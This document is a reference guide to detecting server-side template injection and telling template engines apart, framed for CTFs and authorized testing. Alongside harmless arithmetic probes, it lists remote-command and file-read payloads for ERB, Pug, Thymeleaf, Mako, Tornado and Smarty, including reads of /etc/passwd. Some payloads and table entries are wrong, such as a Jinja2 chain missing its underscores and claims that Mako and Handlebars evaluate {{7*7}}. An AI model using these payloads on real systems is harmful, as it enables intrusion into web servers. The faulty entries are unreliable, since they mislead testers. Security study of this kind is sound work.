# SSTI Detection and Template Engine Fingerprinting Guide

## 1. Initial SSTI Detection Payloads

### Basic Detection Tests
Test these payloads to confirm SSTI vulnerability:

```
${7*7}
{{7*7}}
{{7*'7'}}
<%= 7*7 %>
${{7*7}}
#{7*7}
*{7*7}
```

**Expected Behavior:**
- **Vulnerable:** Returns `49` or `7777777` (depending on engine)
- **Not Vulnerable:** Returns the payload as-is

### Polyglot Detection Payload
```
${{<%[%'"}}%\.
```
This payload may trigger errors that reveal the template engine in error messages.

---

## 2. Template Engine Fingerprinting Flowchart

```
                        [Start: SSTI Detected]
                                 |
                    Test: {{7*7}} or ${7*7}
                                 |
                 +---------------+---------------+
                 |                               |
            Returns 49                      No output/Error
                 |                               |
        +--------+--------+                 Test: <%= 7*7 %>
        |                 |                      |
   Test: {{7*'7'}}   Test: ${7*7}          Returns 49?
        |                 |                      |
   +----+----+       +----+----+            [Ruby: ERB]
   |         |       |         |
Returns     Returns  Returns   Returns
7777777      49      49       Error
   |         |       |         |
[Jinja2]  [Twig]  [Java:]   [Freemarker/
          [Smarty] [Velocity] Velocity]
                    [EL]

        Continue with specific tests below...
```

---

## 3. Engine-Specific Test Cases

### Jinja2 (Python)
**Test Payloads:**
```python
{{7*7}}                          # Returns: 49
{{7*'7'}}                        # Returns: 7777777
{{''.class.mro()[1].subclasses()}} # Returns: List of classes
{{config}}                       # Returns: Config object
{{request.application.__globals__.__builtins__}}
```

**Unique Identifiers:**
- `{{7*'7'}}` returns `7777777`
- `{{config}}` works (Flask-specific)
- `{{''.__class__}}` returns `<class 'str'>`

---

### Twig (PHP)
**Test Payloads:**
```php
{{7*7}}                          # Returns: 49
{{7*'7'}}                        # Returns: 49 (converts string to int)
{{"test"|upper}}                 # Returns: TEST
{{_self}}                        # Returns: Template object
{{_self.env}}                    # Returns: Environment details
{{dump(app)}}                    # Returns: Application data
```

**Unique Identifiers:**
- `{{7*'7'}}` returns `49` (not 7777777)
- `{{_self}}` works
- Filter syntax: `{{"test"|upper}}`

---

### Smarty (PHP)
**Test Payloads:**
```php
{7*7}                            # Returns: 49
{$smarty.version}                # Returns: Smarty version
{"test"|upper}                   # Returns: TEST
{php}echo `id`;{/php}            # Returns: System command output (old versions)
{if 7*7==49}true{/if}           # Returns: true
```

**Unique Identifiers:**
- Uses single braces: `{7*7}`
- `{$smarty.version}` works
- PHP tag syntax in older versions

---

### Freemarker (Java)
**Test Payloads:**
```java
${7*7}                           # Returns: 49
${7*'7'}                         # Error: Can't convert string to number
${"test"?upper_case}             # Returns: TEST
<#assign ex="freemarker.template.utility.Execute"?new()>
${product.class}                 # Returns: Class information
```

**Unique Identifiers:**
- Uses `${...}` syntax
- `${"test"?upper_case}` with `?` operator
- `<#assign>` directive works

---

### Velocity (Java)
**Test Payloads:**
```java
#set($x = 7*7)$x                 # Returns: 49
$x                               # Returns: $x (undefined variable)
#set($str="test")$str.toUpperCase() # Returns: TEST
$class.inspect("java.lang.Runtime")
#foreach($i in [1..5])$i#end    # Returns: 12345
```

**Unique Identifiers:**
- Uses `#set` for variables
- `#foreach` loops
- Method calls: `$str.toUpperCase()`

---

### ERB (Ruby)
**Test Payloads:**
```ruby
<%= 7*7 %>                       # Returns: 49
<%= "test".upcase %>             # Returns: TEST
<%= system("id") %>              # Returns: System command output
<%= File.open('/etc/passwd').read %>
<%= Dir.entries('/') %>          # Returns: Directory listing
```

**Unique Identifiers:**
- Uses `<%= ... %>` syntax
- Ruby method syntax: `.upcase`, `.read`
- `<% ... %>` for code without output

---

### Pug/Jade (Node.js)
**Test Payloads:**
```javascript
#{7*7}                           # Returns: 49
#{function(){return 7*7}()}      # Returns: 49
#{global.process.mainModule.require('child_process').execSync('id').toString()}
- var x = 7*7
= x                              # Returns: 49
```

**Unique Identifiers:**
- Uses `#{...}` for interpolation
- Supports inline JavaScript functions
- Hyphen for code: `- var x = 1`

---

### Handlebars (Node.js)
**Test Payloads:**
```javascript
{{7*7}}                          # Returns: 49 or "7*7" (depends on config)
{{this}}                         # Returns: Current context
{{lookup this 'constructor'}}    # Returns: Constructor function
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{/with}}{{/with}}{{/with}}
```

**Unique Identifiers:**
- Expression syntax: `{{expression}}`
- Helpers: `{{#with}}`, `{{#each}}`
- Limited expression evaluation by default

---

### Thymeleaf (Java)
**Test Payloads:**
```java
[[${7*7}]]                       # Returns: 49
[(${7*7})]                       # Returns: 49 (unescaped)
${T(java.lang.Runtime).getRuntime().exec('id')}
${#strings.toString(7*7)}        # Returns: "49"
```

**Unique Identifiers:**
- Uses `[[${...}]]` or `${...}` syntax
- Spring Expression Language (SpEL)
- `T()` for class access

---

### Mako (Python)
**Test Payloads:**
```python
${7*7}                           # Returns: 49
<%import os%>${os.system('id')}  # Returns: System command output
${7*'7'}                         # Returns: 7777777
${"test".upper()}                # Returns: TEST
```

**Unique Identifiers:**
- Uses `${...}` syntax (like Freemarker but Python)
- `<%import ... %>` for imports
- Python string multiplication behavior

---

### Tornado (Python)
**Test Payloads:**
```python
{{7*7}}                          # Returns: 49
{% import os %}{{os.system('id')}}
{{"test".upper()}}               # Returns: TEST
```

**Unique Identifiers:**
- Similar to Jinja2 but with differences in filters
- `{% import %}` syntax
- Python method syntax

---

## 4. Reference Table: Payloads to Template Engines

| Payload | Jinja2 | Twig | Smarty | Freemarker | Velocity | ERB | Pug | Handlebars | Thymeleaf | Mako |
|---------|--------|------|--------|------------|----------|-----|-----|------------|-----------|------|
| `{{7*7}}` | 49 | 49 | No | No | No | No | No | 49/7*7 | No | 49 |
| `${7*7}` | No | No | No | 49 | No | No | No | No | 49 | 49 |
| `{7*7}` | No | No | 49 | No | No | No | No | No | No | No |
| `<%= 7*7 %>` | No | No | No | No | No | 49 | No | No | No | No |
| `#{7*7}` | No | No | No | No | No | No | 49 | No | No | No |
| `[[${7*7}]]` | No | No | No | No | No | No | No | No | 49 | No |
| `{{7*'7'}}` | 7777777 | 49 | No | No | No | No | No | 7*'7' | No | No |
| `${7*'7'}` | No | No | No | Error | No | No | No | No | Error | 7777777 |
| `{{config}}` | Works | No | No | No | No | No | No | No | No | No |
| `{{_self}}` | No | Works | No | No | No | No | No | No | No | No |
| `{$smarty.version}` | No | No | Works | No | No | No | No | No | No | No |
| `${"test"?upper_case}` | No | No | No | Works | No | No | No | No | No | No |
| `#set($x=1)` | No | No | No | No | Works | No | No | No | No | No |
| `{{this}}` | dict | Works | No | No | No | No | No | Works | No | No |
| `T(java.lang.Runtime)` | No | No | No | No | No | No | No | No | Works | No |

---

## 5. Fingerprinting Decision Tree (Detailed)

### Step 1: Determine Syntax Type
```
Test basic math operations:
├─ {{7*7}} returns 49 → Possibly: Jinja2, Twig, Handlebars, Tornado
├─ ${7*7} returns 49 → Possibly: Freemarker, Thymeleaf, Mako, EL
├─ {7*7} returns 49 → Possibly: Smarty
├─ <%= 7*7 %> returns 49 → Possibly: ERB
└─ #{7*7} returns 49 → Possibly: Pug/Jade
```

### Step 2: Narrow Down Based on String Behavior
```
If {{...}} syntax:
├─ {{7*'7'}} returns 7777777 → Jinja2, Tornado, or Python-based
├─ {{7*'7'}} returns 49 → Twig (PHP type coercion)
└─ {{7*'7'}} returns literal → Handlebars (limited expressions)

If ${...} syntax:
├─ ${7*'7'} returns 7777777 → Mako (Python)
├─ ${7*'7'} returns error → Freemarker, Thymeleaf (Java)
└─ String multiplication not supported → EL
```

### Step 3: Use Engine-Specific Identifiers
```
Jinja2: {{config}}, {{request}}, {%...%}
Twig: {{_self}}, {{dump()}}, Twig filters
Smarty: {$smarty.version}, {if...}
Freemarker: <#assign>, ?upper_case
Velocity: #set, #foreach
ERB: <% code %>, Ruby methods
Pug: #{}, - var, = output
Handlebars: {{#with}}, {{#each}}
Thymeleaf: T(...), [[${...}]]
Mako: <%import%>, Python syntax
```

---

## 6. Advanced Fingerprinting Techniques

### Error Message Analysis
Trigger intentional errors to reveal engine info:
```
{{undefined_variable}}
${nonexistent}
{unknown}
<%= undefined %>
#{null.property}
```

Error messages often contain:
- Engine name and version
- Stack traces showing framework
- Configuration paths

### Context Object Inspection
```
Jinja2:    {{self}}, {{cycler}}, {{joiner}}
Twig:      {{_self}}, {{_context}}
Handlebars: {{@root}}, {{@index}}
Thymeleaf:  ${#ctx}, ${#vars}
```

### Filter/Function Testing
```
Jinja2:      {{"test"|reverse}}
Twig:        {{"test"|reverse}}
Smarty:      {"test"|truncate}
Freemarker:  ${"test"?reverse}
Handlebars:  {{helper "test"}}
```

---

## 7. Quick Reference: Common CTF Engines

### High Probability in CTFs:
1. **Jinja2** (Python/Flask) - Most common
2. **Twig** (PHP/Symfony)
3. **ERB** (Ruby on Rails)
4. **Freemarker** (Java)
5. **Handlebars** (Node.js)

### Quick Elimination Test:
```python
# Test this sequence:
{{7*7}}      # If 49, likely Jinja2/Twig/Handlebars
{{7*'7'}}    # If 7777777, definitely Jinja2
{{config}}   # If object shown, definitely Jinja2/Flask
```

---

## 8. Testing Methodology

### Recommended Testing Order:
1. **Confirm SSTI**: Use basic math `{{7*7}}`, `${7*7}`, etc.
2. **Identify Syntax**: Determine bracket style
3. **Test String Ops**: Check `{{7*'7'}}` behavior
4. **Check Context**: Try engine-specific objects
5. **Verify Filters**: Test filter/function syntax
6. **Confirm with RCE**: Use safe identification payloads

### Safety Notes for CTF Testing:
- Start with non-destructive payloads
- Use mathematical operations first
- Avoid blind command execution
- Check for rate limiting/WAF
- Document each payload response

---

## 9. Troubleshooting

### No Output from Any Payload
- Template rendering might be disabled
- Output might be in different location (HTTP headers, logs)
- Try reflected XSS payloads to confirm injection point
- Check if special characters are filtered

### Inconsistent Results
- Multiple template engines might be in use
- Context-dependent rendering
- Custom template syntax/modifications
- Caching issues

### All Payloads Return Literal Strings
- Not actually SSTI vulnerable
- Template auto-escaping enabled
- Try different injection contexts (attributes, etc.)

---

## 10. Additional Resources

### Payload Lists
- PortSwigger SSTI Research
- HackTricks Template Injection Guide
- PayloadsAllTheThings SSTI Section

### Practice Environments
- PortSwigger Web Security Academy
- HackTheBox Template Challenges
- PentesterLab SSTI Exercises

---

**Note**: This guide is for educational purposes and authorized security testing only. Always obtain proper authorization before testing any system.
